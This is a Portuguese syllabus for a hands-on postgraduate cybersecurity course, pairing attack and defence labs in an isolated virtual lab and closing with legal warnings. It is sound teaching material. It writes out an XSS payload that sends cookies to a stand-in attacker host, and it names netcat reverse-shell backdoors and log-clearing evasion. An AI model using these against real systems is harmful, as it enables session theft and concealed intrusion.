# Pós-Graduação em Cybersecurity — Laboratório Prático de Ataque e Defesa

**Carga horária:** 16 semanas × 4h/semana = 64h presenciais + 32h de laboratório autônomo
**Modalidade:** Prática (cada aula tem fase de ataque e fase de defesa/mitigação no mesmo cenário)
**Pré-requisitos:** Redes TCP/IP, Linux básico, fundamentos de programação
**Bibliografia base anexa ao curso:**

- Moreno, D. *Pentest em Aplicações Web* (Novatec, 2017) — referenciado como [PWEB]
- Binnie, C. *Linux Server Security: Hack and Defend* (Wiley, 2016) — [LSS]
- DELOITTE/FEBRABAN. *Guia de Boas Práticas de Segurança da Informação* (2026) — [FEBRABAN]
- IAEA. *Cybersecurity Assessment Framework for Nuclear Power Plants* — [IAEA-CAF]
- IAEA. *Cyber Supply Chain Risk Management* — [IAEA-SCRM]
- *Plano de Segurança da Informação* (institucional) — [PSI]
- Material IAEA — *Threat Characterization*, *Security Levels*, *Applying the Concepts I/II/III* — [IAEA-TC, IAEA-SL, IAEA-AC]

---

## Princípios pedagógicos

1. Toda aula tem dois lados executados na mesma sessão: **Red Team** (ataque) e **Blue Team** (detecção/contenção/correção). Não há aula puramente teórica.
2. O ambiente é descartável e reproduzível. Os scripts em `/scripts` recriam todo o laboratório do zero.
3. Todo ataque ensinado tem uma defesa equivalente demonstrada no mesmo encontro. Esta correspondência é exigida pela metodologia em sete etapas de [PWEB, cap. 5] e pelo modelo *Threat → Vulnerability → Asset* de [IAEA-TC].
4. Avaliação prática: relatório de pentest segundo template do capítulo 11 de [PWEB] + relatório de hardening segundo controles do [FEBRABAN].
5. Toda atividade ofensiva é executada **exclusivamente** dentro do laboratório isolado (rede `192.168.56.0/24` em modo host-only). Atacar sistemas externos é crime previsto na Lei 12.737/2012.

---

## Arquitetura do laboratório

Três VMs em VirtualBox/KVM, conectadas a uma rede `host-only` isolada:

| Host | SO | IP | Função |
|------|-----|-----|---------|
| `kali-attacker` | Kali Linux 2025.x | 192.168.56.10 | Estação do atacante (Red Team) |
| `victim-web` | Ubuntu 24.04 LTS | 192.168.56.20 | Servidor web vulnerável (DVWA, Juice Shop, WebGoat) |
| `victim-srv` | Ubuntu 24.04 LTS | 192.168.56.30 | Servidor de infraestrutura (SSH, FTP, SMB) hardened progressivamente |

Os scripts `provision_attacker.sh`, `provision_victim_web.sh` e `provision_victim_srv.sh` em `/scripts` provisionam cada VM de forma idempotente.

---

## Estrutura semestral

### **MÓDULO I — FUNDAMENTOS E CARACTERIZAÇÃO DE AMEAÇA** (Semanas 1–4)

#### Semana 1 — Caracterização do adversário e do ambiente
- **Teoria (45 min):** Atributos de ameaça (motivação, capacidade, oportunidade) — [IAEA-TC]; classes 1–4 de ameaça (script kiddie até APT) — [IAEA-TC]; pré-condições de um ataque — [IAEA-TSC].
- **Lab Red Team:** Provisionar `kali-attacker` via `provision_attacker.sh`. Reconhecimento passivo: WHOIS, DNS, Shodan, Pastebin, GitHub dorks — método de [PWEB, §3.1].
- **Lab Blue Team:** Provisionar `victim-web` e `victim-srv`. Inventariar superfície de exposição com `netstat -tlnp`, `ss -tlnp`, `lsof -i`. Documentar o que é visível externamente.
- **Entregável:** Mapa de ativos + matriz Motivação×Capacidade×Oportunidade do alvo.

#### Semana 2 — Reconhecimento ativo e fingerprinting
- **Teoria:** Etapas 1 e 2 da metodologia de sete fases [PWEB, §5]; conceito de *graded approach* e zonas de segurança [IAEA-SL].
- **Lab Red Team:** `nmap` (TCP SYN, UDP, version detection, NSE scripts da categoria `discovery`, `safe`, `default`) — [LSS, cap. 7]. `nping` para construção de pacotes customizados — [LSS, cap. 5]. `whatweb`, `wafw00f`, `dirb`/`gobuster`.
- **Lab Blue Team:** Detectar varreduras com `tcpdump`, `iptables -j LOG` (configuração em [LSS, §6.4]). Implementar **port knocking** com `knockd` para tornar SSH "invisível" — [LSS, cap. 1].
- **Defesa específica:** Configuração `iptables` com `--limit-burst` para mitigar varreduras agressivas — [LSS, §6.5].

#### Semana 3 — Modelagem de risco e níveis de segurança
- **Teoria:** Risk matrix, *Defensive Computer Security Architecture (DCSA)*, decoupling de zonas (integridade x confidencialidade) — [IAEA-SL, IAEA-AC].
- **Lab Red Team:** Mapeamento de aplicação web seguindo OWASP Testing Guide v4.2: enumeração de pontos de entrada, métodos HTTP, comentários, metadados, frameworks — [PWEB, §11.1].
- **Lab Blue Team:** Segmentação de rede com VLAN simulada via `iptables` por interface; aplicação do conceito de *fortificação* (firewall, DMZ, ingress/egress filtering) — [IAEA-AC, slide *Fortification*].
- **Entregável:** Diagrama de zonas e níveis do laboratório (Z1A–Z5B), justificando cada conduit `Sa–Su`.

#### Semana 4 — Cenários de ameaça e cyber kill chain
- **Teoria:** Caracterização de cenário [IAEA-TSC]; Lockheed Martin Cyber Kill Chain (Recon → Weaponization → Delivery → Exploit → Install → C2 → Actions); comparação ataque IT vs. OT — [IAEA-TSC].
- **Lab Red Team:** Construir um cenário completo em papel para o ambiente do laboratório (insider, criminoso financeiro, hacktivista). Identificar TTPs MITRE ATT&CK correspondentes.
- **Lab Blue Team:** Mapear cada etapa do kill chain a um controle do [FEBRABAN] (Conscientização, Monitoramento, Gestão de Identidades, etc.).
- **Avaliação intermediária:** Apresentação oral do cenário (10 min/equipe).

---

### **MÓDULO II — INFRAESTRUTURA: SERVIDORES E REDE** (Semanas 5–8)

#### Semana 5 — Acesso inicial: enumeração de serviços e exploração de banner
- **Lab Red Team:** Nmap NSE — categorias `auth`, `vuln`, `exploit` — [LSS, §7.5–7.7]. Identificação de versões vulneráveis. `searchsploit` na base do Exploit-DB.
- **Lab Blue Team:** Banner suppression em SSH/Apache/nginx; remoção de `ServerTokens` e `ServerSignature`; redução de superfície via `systemctl disable` em serviços não usados.
- **Defesa estrutural:** "Capa de invisibilidade" — Port knocking final + `iptables-persistent` — [LSS, cap. 1].

#### Semana 6 — Quebra de senhas e ataque a credenciais
- **Teoria:** Hashes (MD5, SHA-1, SHA-256, bcrypt), keyspace, modos de ataque [LSS, cap. 9]; políticas fracas de senha [PWEB, §11.1.2].
- **Lab Red Team:** `hashcat` em hashes do `/etc/shadow` — [LSS, §9]. `hydra` contra SSH e formulário web. Construção de wordlist customizada com `cewl` + `crunch`.
- **Lab Blue Team:** Implementação de PAM com `pam_pwquality` (mín. 14 caracteres, classes); `fail2ban` para SSH; rotação obrigatória; integração simulada com PAM (Privileged Access Management) — controle [FEBRABAN módulo 19].
- **Defesa:** Bloqueio progressivo `iptables` com módulo `recent`; chave SSH com passphrase substituindo senha.

#### Semana 7 — Persistência, malware e integridade de filesystem
- **Lab Red Team:** Instalação de backdoor (`netcat` reverse shell — [LSS, cap. 3]; `cron` job malicioso; modificação de binário do sistema). Etapa 5 da metodologia [PWEB, §5].
- **Lab Blue Team:** **AIDE** (Advanced Intrusion Detection Environment) com baseline + verificação periódica — [LSS, cap. 2]. **Linux Malware Detect (LMD)** com `inotify-tools` para monitoramento em tempo real — [LSS, cap. 8]. `md5sum`/`sha256sum` para fingerprinting manual.
- **Defesa específica:** Integração LMD ↔ Apache para varredura de uploads — [LSS, §8.6].

#### Semana 8 — Negação de serviço (DoS/DDoS) e mitigação de rede
- **Teoria:** Ataques de amplificação (DNS, NTP, SNMP), reflection, smurf, Ping of Death, ataque DDoS da Estônia (2007) — [LSS, cap. 4]; **Best Current Practice 38 (BCP 38)** para anti-spoofing.
- **Lab Red Team:** Simulação de SYN flood com `hping3`; UDP flood com `nping`; visualização com Digital Attack Map.
- **Lab Blue Team:** Hardening sysctl: `tcp_syncookies`, `icmp_echo_ignore_broadcasts`, `rp_filter`; rate limiting com `iptables --limit`; `conntrack` tuning — [LSS, §6.5].
- **Avaliação parcial (P1):** Pentest completo do `victim-srv` + relatório de hardening aplicado.

---

### **MÓDULO III — APLICAÇÕES WEB** (Semanas 9–12)

Baseado integralmente em [PWEB, parte II] e OWASP Top 10 (2021/2025).

#### Semana 9 — Injection: SQLi e Command Injection
- **Lab Red Team:** SQLi manual (`UNION`, `error-based`, `boolean-blind`, `time-based`) contra DVWA — [LSS, cap. 10]. Automação com `sqlmap`. Command injection em formulário de ping. Etapa 3 [PWEB, §5].
- **Lab Blue Team:** Refatoração do código PHP para usar **prepared statements** (`PDO::prepare()`) — [PWEB, parte III; LSS, §10.3]. WAF com **ModSecurity + OWASP CRS**. Validação server-side com whitelist.

#### Semana 10 — XSS, CSRF e ataques client-side
- **Lab Red Team:** XSS refletido, persistente e DOM-based; roubo de cookie com `<script>fetch('http://atacante/?c='+document.cookie)</script>`; CSRF com formulário oculto. Categoria 9 do checklist [PWEB, §11.1.9].
- **Lab Blue Team:** Headers `Content-Security-Policy`, `X-Frame-Options`, `HttpOnly`, `Secure`, `SameSite=Strict`; tokens CSRF; sanitização com biblioteca (HTMLPurifier/DOMPurify).

#### Semana 11 — Autenticação, sessão e controle de acesso
- **Lab Red Team:** Bypass de autenticação por SQLi; session fixation; IDOR (Insecure Direct Object Reference); path traversal e LFI/RFI — categorias 3, 4, 5 do checklist [PWEB, §11.1].
- **Lab Blue Team:** **MFA** com TOTP (Google Authenticator); cookies com flags corretas; controle de acesso baseado em papel (RBAC); chroot/`open_basedir` no PHP; controles do módulo *Gestão de Identidades* [FEBRABAN].

#### Semana 12 — Upload, deserialização e APIs
- **Lab Red Team:** Upload irrestrito (web shell PHP/JSP), deserialização insegura, abuso de API REST (BOLA/BFLA do OWASP API Top 10).
- **Lab Blue Team:** Validação de tipo MIME real com `file`, magic bytes; armazenamento fora do webroot; rate limiting de API; autenticação JWT correta. Aplicação do módulo *Proteção de APIs* [FEBRABAN].

---

### **MÓDULO IV — DETECÇÃO, RESPOSTA E GOVERNANÇA** (Semanas 13–16)

#### Semana 13 — Logging, SIEM e detecção
- **Teoria:** Eventos × alertas × falsos positivos [FEBRABAN, módulo Gestão de Incidentes]; modelo NIST CSF (Identify, Protect, Detect, Respond, Recover).
- **Lab Red Team:** Técnicas de evasão: limpeza de `/var/log/auth.log`, supressão de histórico (`unset HISTFILE`), uso de `last`/`lastlog` para forense — perspectiva do atacante.
- **Lab Blue Team:** Stack ELK (Elasticsearch + Logstash + Kibana) ou **Wazuh**; centralização de logs via `rsyslog`; regras de correlação básicas; alerta no Telegram/email.

#### Semana 14 — Resposta a incidentes (IR)
- **Teoria:** Ciclo PICERL (Preparation, Identification, Containment, Eradication, Recovery, Lessons Learned); funções RS.MA-01 a RS.MA-03 do NIST CSF [FEBRABAN, Gestão de Incidentes].
- **Lab Red Team:** Equipe ataca em horário desconhecido (ataque "real" simulado dentro da janela da aula).
- **Lab Blue Team:** Triagem do incidente, contenção (isolamento da VM, bloqueio iptables), erradicação, restauração a partir de snapshot, relatório pós-incidente. Comunicação simulada conforme matriz [FEBRABAN].

#### Semana 15 — Cadeia de suprimentos, terceiros e Cloud
- **Teoria:** Riscos de supply chain (SolarWinds, xz-utils backdoor 2024), modelo de [IAEA-SCRM]; modelo *Zero Trust*; *shared responsibility* em cloud [FEBRABAN, módulos Cloud Security e Gestão de Provedor de Serviços].
- **Lab Red Team:** Análise de SBOM com `syft`; verificação de assinaturas de pacotes; cenário de pacote NPM/PyPI malicioso.
- **Lab Blue Team:** Implementação de baseline CIS Ubuntu 22.04 com `lynis`; container scanning com `trivy`; assinatura de imagens com `cosign`.

#### Semana 16 — Avaliação final integrada (P2)
- **Capture the Flag interno (4h):** Cada equipe recebe um ambiente provisionado por instrutor com 6 vulnerabilidades plantadas (de Sema. 5–12). Pontuação por flag obtida + qualidade do relatório de pentest (template [PWEB, cap. 11]) + qualidade do plano de remediação (alinhado a [FEBRABAN] e [PSI]).

---

## Critérios de avaliação

| Componente | Peso | Base |
|------------|------|------|
| Relatórios semanais de laboratório (4 melhores notas dos 16) | 20% | Template OWASP/PWEB |
| Avaliação parcial P1 (semana 8) — pentest + hardening | 25% | Critério técnico de execução |
| Avaliação parcial P2 (CTF semana 16) | 35% | Flags + relatório |
| Apresentação de cenário (semana 4) | 10% | Coerência com IAEA-TSC |
| Participação em laboratório | 10% | Presença e execução |

---

## Como executar este curso

1. Distribuir aos alunos o repositório com `/scripts`, `/labs`, `/docs`.
2. Antes da Semana 1, alunos provisionam o laboratório executando, na ordem:
   ```bash
   bash scripts/provision_attacker.sh
   bash scripts/provision_victim_web.sh
   bash scripts/provision_victim_srv.sh
   ```
3. Cada semana possui um arquivo `labs/semana_NN_*.md` com objetivos, comandos, esperado-vs-observado e questões para o relatório.
4. O instrutor mantém um repositório paralelo com **flags** e **soluções**, distribuído apenas após o término de cada módulo.

---

## Aviso legal (obrigatório repassar aos alunos no Dia 1)

Toda execução de técnica ofensiva fora do ambiente isolado configurado por estes scripts constitui crime tipificado pela **Lei 12.737/2012** (Lei Carolina Dieckmann) e pelo **art. 154-A do Código Penal**, com pena de detenção de 3 meses a 1 ano e multa, podendo ser agravada conforme o resultado. O conteúdo deste curso só pode ser aplicado a sistemas próprios ou com **autorização formal por escrito** do proprietário, conforme exigido pelos próprios autores em [PWEB, cap. 11.4].
